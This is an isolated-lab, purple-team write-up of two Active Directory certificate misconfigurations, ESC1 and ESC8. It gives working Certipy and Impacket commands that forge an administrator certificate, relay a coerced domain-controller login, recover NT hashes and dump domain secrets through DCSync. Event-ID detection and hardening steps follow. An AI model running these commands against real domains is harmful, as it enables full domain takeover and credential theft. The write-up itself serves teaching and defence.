# Attacking AD CS — ESC1 & ESC8 (Lab Writeup)

A full attack-to-defense walkthrough of two classic **Active Directory Certificate Services (AD CS)** misconfigurations, carried out end-to-end in an **isolated lab**. The goal is not just to exploit, but to show — for each weakness — how to **detect** it and how to **fix** it (a purple-team approach).

> ⚠️ **Scope & ethics.** This was performed on a self-built, network-isolated lab with no connectivity to any production or third-party system. All identifiers below (domain, hostnames, accounts, templates) are **generic placeholders**. No real credentials, certificates or password hashes are published.

---

## 1. Why AD CS matters

AD CS is the PKI role in Windows Server: it issues the certificates used for user/machine authentication, encryption and code signing. Because it is deeply integrated with Active Directory, a single poorly-restricted **certificate template** or **enrollment service** can let an ordinary domain user obtain an authentication certificate for a privileged account — and from there, take over the whole domain. These weaknesses, catalogued by SpecterOps as **ESC1–ESC8**, are configuration issues (not software bugs), so they are fixed by auditing and hardening rather than by patching.

Two scenarios are covered here:

- **ESC1** — a template that lets the requester supply an arbitrary subject.
- **ESC8** — NTLM relay to the CA's HTTP Web Enrollment endpoint.

---

## 2. Lab setup

A small isolated Active Directory domain (`CORP.LOCAL`), host-only network, no internet:

| Host | Role |
|------|------|
| `DC01` | Domain controller (AD DS, KDC) |
| `CA01` | Enterprise CA with the **Web Enrollment** role installed over HTTP |
| `CLIENT01` | Domain-joined workstation |
| Attacker | Linux box with Certipy, Impacket, a coercion tool and BloodHound |

The starting point is a **standard domain user** (member of `Domain Users` only) — no prior privileges.

**Tools:** [Certipy](https://github.com/ly4k/Certipy), [Impacket](https://github.com/fortra/impacket), a coercion utility (MS-EFSRPC), [BloodHound](https://github.com/SpecterOps/BloodHound).

---

## 3. Background concepts

- **PKINIT** — Kerberos extension (RFC 4556) that lets a client authenticate with a certificate carrying the *Client Authentication* EKU; the KDC returns a TGT for the identity in the certificate. This is what turns a fraudulently-obtained certificate into an authenticated session without ever knowing the password.
- **UnPAC-the-hash** — a successful PKINIT exchange returns, inside the PAC, data that allows recovering the account's NT hash. Certipy's `auth` command does this, producing a hash usable for Pass-the-Hash / DCSync.
- **DCSync** — abuses the AD replication API (MS-DRSR) to ask a DC to replicate secrets. Domain controller machine accounts natively hold replication rights.

---

## 4. Enumeration

From the attacker box, authenticated only as the low-privilege user, enumerate vulnerable templates and CA configuration:

```bash
certipy find -u lowpriv@CORP.LOCAL -p '<password>' -dc-ip <DC_IP> \
  -vulnerable -stdout
```

The output flags two problems:

- A template enrollable by `Domain Users`, with **"Supply in the request"** subject and a Client Authentication EKU → **ESC1**.
- The CA exposes **Web Enrollment over HTTP** with no Extended Protection → **ESC8**.

---

## 5. ESC1 — subject impersonation

The vulnerable template lets the requester choose the subject. Request a certificate as the low-privilege user but specify a **privileged account** as the UPN:

```bash
certipy req -u lowpriv@CORP.LOCAL -p '<password>' -dc-ip <DC_IP> \
  -target <CA_IP> -ca <CA_NAME> -template <VULN_TEMPLATE> \
  -upn administrator@CORP.LOCAL
```

Then use the resulting certificate to authenticate via PKINIT and recover the account's NT hash:

```bash
certipy auth -pfx administrator.pfx -dc-ip <DC_IP>
```

**Result:** a valid NT hash for the privileged account (`<NT_HASH redacted>`), obtained from a single standard domain account. That hash can then be used for Pass-the-Hash to prove access on `DC01`.

---

## 6. ESC8 — NTLM relay to Web Enrollment

Because Web Enrollment runs over HTTP without EPA, authentication can be relayed to it. Start a relay listener, then coerce the domain controller into authenticating to the attacker:

```bash
# Terminal 1 — relay to the Web Enrollment endpoint
certipy relay -target http://<CA_IP> -template DomainController

# Terminal 2 — coerce DC01 (MS-EFSRPC)
<coercion-tool> -d CORP.LOCAL <attacker_ip> <dc_ip>
```

The relay yields a certificate for the **DC machine account**, which is then turned into its NT hash the same way as ESC1:

```bash
certipy auth -pfx dc01.pfx -dc-ip <DC_IP>
```

---

## 7. Impact — DCSync

A domain controller's machine account natively holds replication rights, so its hash is directly usable for **DCSync** to dump domain secrets:

```bash
impacket-secretsdump 'CORP.LOCAL/dc01$@<DC_IP>' \
  -hashes <redacted> -just-dc
```

**Result:** full domain compromise from a single unprivileged account — no software vulnerability, only configuration. For ethics, the `krbtgt` hash was **not** used to forge a Golden Ticket; only the risk is documented.

---

## 8. Detection

With AD CS and advanced auditing enabled on the CA and DC:

| Host | Event ID | Detection idea |
|------|----------|----------------|
| CA | 4886 / 4887 | Certificate requested/issued where the SAN/UPN is a privileged account but the requester is a **different** account |
| DC | 4768 | TGT issued via **certificate (PKINIT)** for a privileged or DC machine account, outside a known maintenance window |
| CA / DC | 4624 (type 3) | Several network logons to the CA immediately followed by a 4886/4887 → relay pattern |
| DC | 4662 | Replication-rights access (DS-Replication-Get-Changes) by a non-DC, non-backup account → DCSync |

---

## 9. Hardening

**ESC1 — fix the template:**
- Subject name: switch **"Supply in the request"** → **"Build from this Active Directory information"**.
- Require **CA manager approval** for issuance.
- Remove broad enrollment rights (`Domain Users`); restrict to a dedicated, named group.

**ESC8 — fix Web Enrollment:**
- Remove the Web Enrollment role if it is not strictly needed, **or**
- Force **HTTPS** and enable **Extended Protection for Authentication (EPA)**, which blocks relay of captured NTLM.

**General AD CS hygiene:**
- Audit all templates regularly for the "subject-supplied + auth EKU + broad enrollment" combination.
- Disable NTLM where possible; at minimum enforce SMB signing and EPA on CA web services.
- Restrict and monitor replication rights (DS-Replication-Get-Changes / -All).
- Rotate the `krbtgt` password, especially after any suspected AD CS / DCSync incident.
- Feed the detection rules above into the SIEM and test them with periodic purple-team exercises.

Verification after each fix: re-run `certipy find -vulnerable` (the template should no longer be flagged) and re-attempt the relay (it should fail).

---

## 10. Takeaways

- The whole chain needed **zero initial privilege** — just one `Domain Users` account.
- No exploit, no CVE: only misconfigurations that are common on legacy or un-audited CAs.
- The chain runs in **minutes**, so detection has to fire on the *first* abnormal certificate request, not afterwards.
- Every offensive step here maps to a concrete, cheap defensive control.

---

## References

- W. Schroeder & L. Christensen, *Certified Pre-Owned: Abusing Active Directory Certificate Services*, SpecterOps, 2021.
- Microsoft, *Active Directory Certificate Services Overview*, Microsoft Learn.
- MITRE ATT&CK: [T1649](https://attack.mitre.org/techniques/T1649/), [T1003.006](https://attack.mitre.org/techniques/T1003/006/), [T1187](https://attack.mitre.org/techniques/T1187/).
- Certipy — https://github.com/ly4k/Certipy
- Impacket — https://github.com/fortra/impacket
